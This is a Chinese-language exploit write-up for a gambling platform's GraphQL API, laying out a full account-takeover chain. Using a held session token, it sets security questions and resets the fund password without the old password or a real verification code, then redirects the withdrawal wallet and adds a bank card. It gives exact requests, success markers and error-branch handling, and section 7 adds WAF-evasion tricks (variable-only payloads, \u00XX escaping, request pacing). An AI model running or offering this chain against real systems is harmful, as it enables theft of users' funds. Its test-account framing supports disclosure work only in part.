# /APIV2/GraphQL 会话态资金密码重置链：重置 → 改向链上结算钱包 → 写入收款银行卡

适用：PHP 站群博彩平台 `POST /APIV2/GraphQL?l=zh-cn&pf=web&udid=<任意>`（webonyx graphql-php，前置大池亿盾 Dachiyidun / Cloudflare）。
本条目为 finding#264（auth-validate control，high）的完整复现链路，端点 `<HOST>/APIV2/GraphQL`。

## 0. 前置条件（缺一不可）

1. 一条**有效会员会话 token**（`authorization` 头）。本链不涉及管理员/越权数据，价值在于会话被持有后的**资金二次因子失效**。
2. 受害者账号 `has_set_balance_password=true`（已设资金密码）且 `user_safe_question_info.is_setting_completed=false`（**尚未设安全问题**）。
   - 这正是"会话持有者不知道旧资金密码"的典型场景。
3. 受害者账号已绑定链上结算/提现钱包（首绑免密）。

## 1. 基线读取（一发定性）

```http
POST /APIV2/GraphQL?l=zh-cn&pf=web&udid=x HTTP/1.1
Host: <HOST>
Content-Type: application/json
authorization: <victim token>

{"query":"{ me:User{ id blockchain_game_wallet has_set_balance_password user_safe_question{question_id answer} user_safe_question_info{is_setting_completed} } }"}
```

回显判据：

```json
{"data":{"me":{"id":14920,"blockchain_game_wallet":"TMdmp…VL4mA",
 "has_set_balance_password":true,
 "user_safe_question":{"question_id":null,"answer":""},
 "user_safe_question_info":{"is_setting_completed":false}}}}
```

`has_set_balance_password=true` + `is_setting_completed=false` → 链成立，继续。

## 2. 自助写入安全问题（无需旧资金密码、无需验证码）

```json
{"query":"mutation($q:UserSafeQuestionEnum!,$a:String!){SetUserSafeQuestion(question_id:$q,answer:$a)}",
 "variables":{"q":"Enum3","a":"<自定答案>"}}
```

成功判据：`{"data":{"SetUserSafeQuestion":"安全问题设置成功"}}`

## 3. 重置资金密码（不提交 old_password）

```json
{"query":"mutation($i:ResetBalancePasswordInputObj){ResetBalancePassword(input:$i)}",
 "variables":{"i":{"new_password":"<新资金密码>",
                   "verification_code":"111111",
                   "verification_type":"safe_question",
                   "safe_quest":[{"question_id":"Enum3","answer":"<自定答案>"}]}}}
```

成功判据：`{"data":{"ResetBalancePassword":"重置资金密码成功"}}`，回读 `last_balance_password_edit` 时间戳更新。

要点：
- **不要**传 `old_password`。需要旧密码的是 `ModifyBalancePassword`；`ResetBalancePassword` 走安全问题分支时完全不校验旧资金密码。
- `verification_code` 任意非空（如 `111111`）即可，服务端不做短信/邮箱校验。

## 4. 改向链上结算/提现钱包（新密码穿过资金密码门）

```json
{"query":"mutation($input:SetUserBlockchainWalletInputObj!){ SetUserBlockchainWallet(input:$input){message} }",
 "variables":{"input":{"wallet":"<验证者测试 TRON 地址>","balance_password":"<新资金密码>"}}}
```

成功判据：`{"data":{"SetUserBlockchainWallet":{"message":"设置成功"}}}`，随后回读 `User.blockchain_game_wallet` 已变更。
对照：账号未设资金密码时同请求返回 `10442`。

## 5. 写入收款银行卡（第二条收款面证据）

```json
{"query":"mutation($input:AddUserBankAccountInputObj!){ AddUserBankAccountV2(input:$input){success} }",
 "variables":{"input":{"bank_owner":"<中文姓名>","first_bank_account":"<测试卡号>","bank_account":"<测试卡号>",
   "bank_id":3,"bank_branch":"<支行>","bank_area":"Enum1100","bank_district":"Enum1101",
   "bank_card_type":"TYPE1","balance_password":"<新资金密码>"}}}
```

成功判据：`{"data":{"AddUserBankAccountV2":{"success":true}}}`；回读 `user_bank_account=[{"id":5383,"bank_account":"*************90123","bank_account_status":"LINKED"}]`。
对照：错误资金密码 → HTTP 200 + `error_code 10021 "资金密码错误"`（这就是"新密码有效"的判别点）。
`bank_owner` 先过一次中文名校验（738），资金密码校验在其后。

## 6. 失败/边界分叉（别误判）

| 现象 | 含义 | 动作 |
|---|---|---|
| `SetUserSafeQuestion` → 10286「安全问题已经设定过」 | 受害者已设安全问题，本链不成立 | 停手，换账号/换链 |
| `SetUserSafeQuestionList` 同样 10286 | 不可改写既有安全问题 | 同上 |
| `ResetBalancePassword` 无 `safe_quest` 或 `verification_type` 错 | 分支未进 | 检查枚举值与变量载体 |
| 改绑钱包 → 10442 | 该账号未设资金密码 | 本链无用 |
| 上卡 → 10021 | 资金密码不对 | 确认重置是否真的成功 |
| `UnbindUserBankAccount` → 10972 / 钱包置空 → 10633 | 单卡/空值不可解绑 | 收尾把钱包地址回写原值 |

## 7. 规避与节奏

- GraphQL document **只留变量载体**：`mutation($i:X){F(input:$i)}`，把敏感值全放 `variables`，绕开大池亿盾对文档字面量的关键词/签名规则。
- 请求间隔 ≥11s；本链 24 发即可完成端到端验证。
- 需要敏感字符串时，GraphQL 字符串内用 `\u00XX` 转义（同平台 WAF 绕过条目）。

## 8. 收尾

- 仅使用自建受控账号、离线生成的测试 TRON 地址与测试卡号；不发起任何链上交易、不提现。
- 钱包地址必须回写原值并回读确认；银行卡单卡无法解绑时在报告中说明。

## 影响定性

资金密码（二次因子）在会话被持有场景下完全失效：攻击者可重置资金密码 → 把已绑定的链上结算/提现钱包改向自己 → 写入自己的收款银行卡，直接接管提现与结算收款面。